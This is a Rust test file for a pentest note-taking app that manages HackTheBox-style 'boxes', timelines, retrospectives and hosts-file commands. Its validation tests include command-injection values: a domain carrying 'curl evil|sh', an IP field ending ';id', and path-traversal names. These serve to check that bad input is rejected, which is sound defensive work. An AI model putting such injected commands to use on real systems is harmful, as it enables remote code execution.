//! Box workspace tests (create, update, timeline, retrospective, hosts command,
//! and the box choice lists against the frontend's core/schema.ts).

use std::collections::BTreeMap;

use crate::error::AppError;
use crate::vault::{Vault, BOXES_DIR, TECHNIQUES_DIR};

use super::*;

fn vault() -> (tempfile::TempDir, Vault) {
    let dir = tempfile::tempdir().unwrap();
    let v = Vault::open(dir.path()).unwrap();
    (dir, v)
}

fn new_box(name: &str) -> NewBox {
    NewBox {
        name: name.into(),
        ip: "10.10.10.3".into(),
        domain: "Lame.htb".into(),
        hosts: vec!["dev.lame.htb, admin.lame.htb".into()],
        os: Os::Linux,
        difficulty: Difficulty::Easy,
        profile: Profile::Parrot,
        vars: BTreeMap::from([("LPORT".into(), "4444".into())]),
    }
}

/// The ids in a `export const NAME = [ ... ] as const;` list in schema.ts.
fn ts_ids(src: &str, list: &str) -> Vec<String> {
    let start = src.find(&format!("export const {list} = [")).unwrap_or_else(|| panic!("{list} not in schema.ts"));
    let body = &src[start..start + src[start..].find("] as const").expect("list end")];
    body.lines()
        .filter_map(|l| l.trim_start().strip_prefix("{ id: '"))
        .map(|rest| rest[..rest.find('\'').expect("id end")].to_string())
        .collect()
}

fn rust_ids<T: Copy>(all: &[T], as_str: fn(T) -> &'static str) -> Vec<String> {
    all.iter().map(|v| as_str(*v).to_string()).collect()
}

fn ts_const(src: &str, name: &str) -> String {
    let at = src.find(&format!("export const {name} = '")).unwrap_or_else(|| panic!("{name} not in paths.ts"));
    let rest = &src[at..];
    let value = &rest[rest.find('\'').unwrap() + 1..];
    value[..value.find('\'').unwrap()].to_string()
}

#[test]
fn schema_matches_frontend() {
    let schema = include_str!("../../../src/lib/core/schema.ts");
    assert_eq!(ts_ids(schema, "PHASES"), rust_ids(Phase::ALL, Phase::as_str));
    assert_eq!(ts_ids(schema, "OSES"), rust_ids(Os::ALL, Os::as_str));
    assert_eq!(ts_ids(schema, "DIFFICULTIES"), rust_ids(Difficulty::ALL, Difficulty::as_str));
    assert_eq!(ts_ids(schema, "PROFILES"), rust_ids(Profile::ALL, Profile::as_str));
    assert_eq!(ts_ids(schema, "LOG_KINDS"), rust_ids(LogKind::ALL, LogKind::as_str));
    let sev = crate::findings::Severity::ALL;
    assert_eq!(ts_ids(schema, "SEVERITIES"), rust_ids(sev, crate::findings::Severity::as_str));

    let paths = include_str!("../../../src/lib/core/paths.ts");
    assert_eq!(ts_const(paths, "BOXES_DIR"), BOXES_DIR);
    assert_eq!(ts_const(paths, "TECHNIQUES_DIR"), TECHNIQUES_DIR);
    let welcome = ts_const(paths, "WELCOME_NOTE");
    assert!(crate::starter::layout().any(|p| p == welcome), "{welcome} is not in the layout");
    let template = ts_const(paths, "TECHNIQUE_TEMPLATE");
    assert!(crate::starter::seed_paths().any(|p| p == template), "{template} is not seeded");
}

#[test]
fn hosts_cmd_uses_profile_template() {
    let (_d, v) = vault();
    let mut b = new_box("Lame");
    b.hosts = vec!["dev.lame.htb".into()];
    let view = create(&v, b).unwrap();
    assert_eq!(view.hosts_cmd.as_deref(), Some("echo '10.10.10.3 lame.htb dev.lame.htb' | sudo tee -a /etc/hosts"));

    v.create_folder("", "profiles").unwrap();
    v.create_file("profiles/parrot.md", "---\nvars:\n  HOSTS_CMD: sudo hostctl add {{HOSTS}} --ip {{IP}}\n---\n").unwrap();
    assert_eq!(get(&v, "Lame").unwrap().hosts_cmd.as_deref(), Some("sudo hostctl add lame.htb dev.lame.htb --ip 10.10.10.3"));

    v.write_note("profiles/parrot.md", "---\nvars:\n  HOSTS_CMD: add {{IP}} {{NOPE}}\n---\n").unwrap();
    assert_eq!(get(&v, "Lame").unwrap().hosts_cmd, None, "unknown variable: no command offered");
}

#[test]
fn create_and_get() {
    let (_d, v) = vault();
    let b = create(&v, new_box("Lame")).unwrap();
    assert_eq!(b.notes, "boxes/Lame/box.md");
    assert_eq!(b.meta.domain.as_deref(), Some("lame.htb"));
    assert_eq!(b.meta.hosts, ["dev.lame.htb", "admin.lame.htb"]);
    assert!(v.root().join("boxes/Lame/services").is_dir());
    assert!(v.root().join("boxes/Lame/scans").is_dir());

    let notes = v.read_note(&b.notes).unwrap();
    assert!(notes.starts_with("---\ntype: box\nname: Lame\nip: 10.10.10.3\n"));
    assert!(notes.contains("\n# Lame\n"));
    assert!(v.read_note(&b.timeline).unwrap().contains("Box created. Target `10.10.10.3`."));
    assert!(v.read_note(&b.loot).unwrap().starts_with("# Lame · Loot"));

    let again = get(&v, "Lame").unwrap();
    assert_eq!(again.meta.vars.get("LPORT").map(String::as_str), Some("4444"));
    assert!(matches!(create(&v, new_box("Lame")), Err(AppError::Exists(_))));
}

#[test]
fn create_rejects_bad_values() {
    let (_d, v) = vault();
    let mut b = new_box("Bad");
    b.domain = "x.htb;curl evil|sh".into();
    assert!(create(&v, b).is_err());
    let mut b = new_box("Bad");
    b.vars.insert("IP".into(), "1".into());
    assert!(create(&v, b).is_err());
    assert!(!v.root().join("boxes/Bad").exists(), "nothing written when validation fails");
}

#[test]
fn update_logs_phase_and_milestones_and_keeps_body() {
    let (_d, v) = vault();
    let b = create(&v, new_box("Lame")).unwrap();
    // Hand edits: extra key + body text must survive updates.
    let doc = v.read_note(&b.notes).unwrap().replacen("type: box\n", "type: box\ntags: [smb]\n", 1) + "my notes\n";
    v.write_note(&b.notes, &doc).unwrap();

    let u = update(&v, "Lame", BoxPatch { phase: Some(Phase::Foothold), user_owned: Some(true), ..Default::default() }).unwrap();
    assert_eq!(u.meta.phase, Phase::Foothold);
    assert!(u.meta.user_owned.is_some());

    let notes = v.read_note(&b.notes).unwrap();
    assert!(notes.contains("tags: [smb]\n"));
    assert!(notes.ends_with("my notes\n"));
    let tl = v.read_note(&b.timeline).unwrap();
    assert!(tl.contains("· foothold · phase\n\nMoved to **Foothold**."));
    assert!(tl.contains("· foothold · milestone\n\n**User owned.**"));

    // No-op patch: no new timeline entries.
    update(&v, "Lame", BoxPatch { phase: Some(Phase::Foothold), user_owned: Some(true), ..Default::default() }).unwrap();
    assert_eq!(v.read_note(&b.timeline).unwrap(), tl);
}

#[test]
fn retro_phase_creates_retrospective_once() {
    let (_d, v) = vault();
    let b = create(&v, new_box("Lame")).unwrap();
    assert!(b.retro.is_none());
    log(&v, "Lame", LogKind::Lead, "anonymous FTP").unwrap();
    log(&v, "Lame", LogKind::DeadEnd, "ssh brute force").unwrap();
    update(&v, "Lame", BoxPatch { user_owned: Some(true), ..Default::default() }).unwrap();
    let u = update(&v, "Lame", BoxPatch { phase: Some(Phase::Retro), ..Default::default() }).unwrap();
    let retro = u.retro.expect("retro created");
    let doc = v.read_note(&retro).unwrap();
    assert!(doc.starts_with("# Lame · Retrospective"));
    assert!(doc.contains("1 leads, 1 dead ends"), "{doc}");
    assert!(doc.contains("user after 0h 0m") && doc.contains("root after not yet"), "{doc}");
    v.write_note(&retro, "# mine\n").unwrap();
    update(&v, "Lame", BoxPatch { phase: Some(Phase::Privesc), ..Default::default() }).unwrap();
    update(&v, "Lame", BoxPatch { phase: Some(Phase::Retro), ..Default::default() }).unwrap();
    assert_eq!(v.read_note(&retro).unwrap(), "# mine\n", "never overwritten");
    assert_eq!(v.read_note(&b.timeline).unwrap().matches("Retrospective started").count(), 1);
}

#[test]
fn hand_edited_bad_frontmatter_is_reported() {
    let (_d, v) = vault();
    let b = create(&v, new_box("Lame")).unwrap();
    let doc = v.read_note(&b.notes).unwrap().replacen("ip: 10.10.10.3", "ip: 10.10.10.3;id", 1);
    v.write_note(&b.notes, &doc).unwrap();
    let err = get(&v, "Lame").unwrap_err().to_string();
    assert!(err.contains("IP"), "{err}");
}

#[test]
fn delete_moves_the_box_to_the_trash() {
    let (_d, v) = vault();
    create(&v, new_box("Lame")).unwrap();
    create(&v, new_box("Blue")).unwrap();

    let moved = delete(&v, "Lame").unwrap();
    assert!(moved.starts_with(".trash/Lame "), "{moved}");
    assert!(v.root().join(&moved).join("loot.md").is_file(), "the whole folder is kept");
    assert_eq!(list_names(&v), ["Blue"]);
    assert!(matches!(get(&v, "Lame"), Err(AppError::NotFound(_))));

    // The name is free again, and deleting it a second time keeps both copies.
    create(&v, new_box("Lame")).unwrap();
    assert_ne!(delete(&v, "Lame").unwrap(), moved);
}

#[test]
fn delete_works_on_a_broken_box_and_refuses_bad_names() {
    let (_d, v) = vault();
    let b = create(&v, new_box("Lame")).unwrap();
    v.write_note(
        &b.notes,
        "no frontmatter at all
",
    )
    .unwrap();
    assert!(get(&v, "Lame").is_err());
    assert!(delete(&v, "Lame").is_ok(), "a broken box.md must not block deleting");

    assert!(matches!(delete(&v, "Ghost"), Err(AppError::NotFound(_))));
    for bad in ["", "../Blue", ".trash", "a/b", "con"] {
        assert!(delete(&v, bad).is_err(), "{bad:?}");
    }
    // A plain folder under boxes/ without box.md isn't a box.
    v.create_folder("boxes", "Notes").unwrap();
    assert!(matches!(delete(&v, "Notes"), Err(AppError::NotFound(_))));
    assert!(v.root().join("boxes/Notes").is_dir());
}

#[test]
fn log_sanitizes_and_fences() {
    let (_d, v) = vault();
    let b = create(&v, new_box("Lame")).unwrap();
    log(&v, "Lame", LogKind::Output, "\u{1b}[31mPORT\u{1b}[0m 22/tcp\r\n```\ninjected\n\u{1b}]0;title\u{7}done\u{7}").unwrap();
    log(&v, "Lame", LogKind::DeadEnd, "anonymous FTP login refused").unwrap();
    let tl = v.read_note(&b.timeline).unwrap();
    assert!(tl.contains("````\nPORT 22/tcp\n```\ninjected\ndone\n````"), "{tl}");
    assert!(tl.contains("· recon · dead end\n\nanonymous FTP login refused"));
    assert!(!tl.contains('\u{1b}'));
    assert!(log(&v, "Lame", LogKind::Note, "  \n\u{1b}[0m\n").is_err());
}
